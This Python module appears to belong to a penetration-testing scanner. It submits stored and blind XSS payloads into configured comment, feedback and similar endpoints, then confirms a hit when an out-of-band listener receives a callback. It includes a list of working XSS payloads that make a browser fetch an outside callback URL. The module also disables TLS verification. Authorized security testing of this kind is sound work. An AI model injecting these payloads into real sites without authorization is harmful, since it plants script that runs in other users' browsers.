#!/usr/bin/env python3
"""blind_xss.py - stored/blind XSS confirmed by an OOB callback.

Submits a payload containing an interactsh URL into configured stored fields
(comment, profile, feedback, ticket, etc.). A finding is reported only when the
OOB listener receives a callback carrying the token; submission alone is not a
finding.

Config (--xss xss.json):

{
  "confirm": true,
  "allow_state_change": true,
  "wait_seconds": 30,
  "payload": "<script src=\"{{oob}}\"></script><img src=x onerror=\"fetch('{{oob}}')\">",
  "endpoints": [
    {"method": "POST", "path": "/api/comments",
     "body": {"text": "{{payload}}"}},
    {"method": "POST", "path": "/feedback",
     "body": {"message": "{{payload}}"}, "headers": {"Content-Type": "application/json"}}
  ]
}
"""
import json
from typing import List
from urllib.parse import urljoin

import requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()
FINDINGS = []
_SEEN = set()
DEFAULT_PAYLOADS = [
    '<script src="{{oob}}"></script>',
    '<img src=x onerror="fetch(`{{oob}}`)">',
    '<svg onload="fetch(`{{oob}}`)">',
    '<iframe src="{{oob}}"></iframe>',
    '![x]({{oob}})',
    '<meta http-equiv="refresh" content="0;url={{oob}}">',
    '"><svg/onload="fetch(`{{oob}}`)">',
    '<details open ontoggle="fetch(`{{oob}}`)">',
    '<video><source onerror="fetch(`{{oob}}`)">',
    '<body onpageshow="fetch(`{{oob}}`)">',
]


def finding(severity, title, url, detail="", evidence="", request=None,
            response=None, confidence="confirmed"):
    key = (title, url)
    if key in _SEEN:
        return None
    _SEEN.add(key)
    f = {"module": "blind_xss", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": (evidence or "")[:500],
         "confidence": confidence}
    if request:
        f["request"] = request
    if response:
        f["response"] = response
    FINDINGS.append(f)
    print(f"\033[1;31m[{severity}]\033[0m {title} :: {detail}", flush=True)
    return f


def _render(value, variables):
    if isinstance(value, dict):
        return {k: _render(v, variables) for k, v in value.items()}
    if isinstance(value, list):
        return [_render(v, variables) for v in value]
    if isinstance(value, str):
        for k, v in variables.items():
            value = value.replace("{{" + k + "}}", str(v))
    return value


def _session(headers):
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    s.headers.update(headers or {})
    return s


def run(targets: List[str], xss: str = None, oob=None, identities: str = None,
        auth_token: str = None):
    if not xss:
        print("[SKIP] blind_xss: no --xss config", flush=True)
        return []
    try:
        cfg = json.load(open(xss))
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] blind_xss: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_state_change") is not True:
        print("[REFUSE] blind_xss: confirm and allow_state_change must be true",
              flush=True)
        return []
    if oob is None:
        print("[SKIP] blind_xss: requires --oob-auto", flush=True)
        return []

    headers = dict(cfg.get("headers") or {})
    if identities:
        try:
            import identity
            idents = identity.identities(identities)
            headers.update(identity.headers(idents.get("owner")))
        except Exception:  # noqa: BLE001
            pass
    if auth_token:
        headers.setdefault("Authorization", f"Bearer {auth_token}")
    session = _session(headers)
    if cfg.get("payloads"):
        templates = list(cfg["payloads"])
    elif cfg.get("payload"):
        templates = [cfg["payload"]]
    else:
        templates = DEFAULT_PAYLOADS
    templates = templates[:int(cfg.get("max_payloads", 4))]
    wait_seconds = int(cfg.get("wait_seconds", 20))

    for base in targets:
        ok, why = probe_reachable(requests.Session(), base)
        if not ok:
            unreachable_report(__name__, base, why)
            continue
        for spec in cfg.get("endpoints") or []:
            path = spec.get("path") or spec.get("url")
            if not path:
                continue
            url = path if str(path).startswith(("http://", "https://")) else urljoin(base, path)
            method = str(spec.get("method") or "POST").upper()
            req_headers = {**headers, **(spec.get("headers") or {})}
            for template in templates:
                token = oob.token("xss")
                callback = oob.url(token)
                payload = template.replace("{{oob}}", callback)
                body = _render(spec.get("body") or {"message": "{{payload}}"},
                               {"payload": payload, "oob": callback})
                try:
                    r = session.request(method, url, json=body,
                                        headers=req_headers, timeout=15,
                                        verify=False, allow_redirects=False)
                except Exception as e:  # noqa: BLE001
                    print(f"[skip] blind_xss: {method} {url}: {e}", flush=True)
                    continue
                print(f"[>] stored payload sent: {method} {url} ({r.status_code})",
                      flush=True)
                hit = oob.wait(token, timeout=wait_seconds)
                if hit:
                    finding("CRITICAL", "Stored/blind XSS confirmed via OOB", url,
                            "OOB callback received after stored payload submission",
                            json.dumps(hit)[:400],
                            request={"method": method, "url": url},
                            response={"status": r.status_code,
                                      "excerpt": (r.text or "")[:300]})
                    break
    return FINDINGS


if __name__ == "__main__":
    import sys
    print(run(sys.argv[1:]))
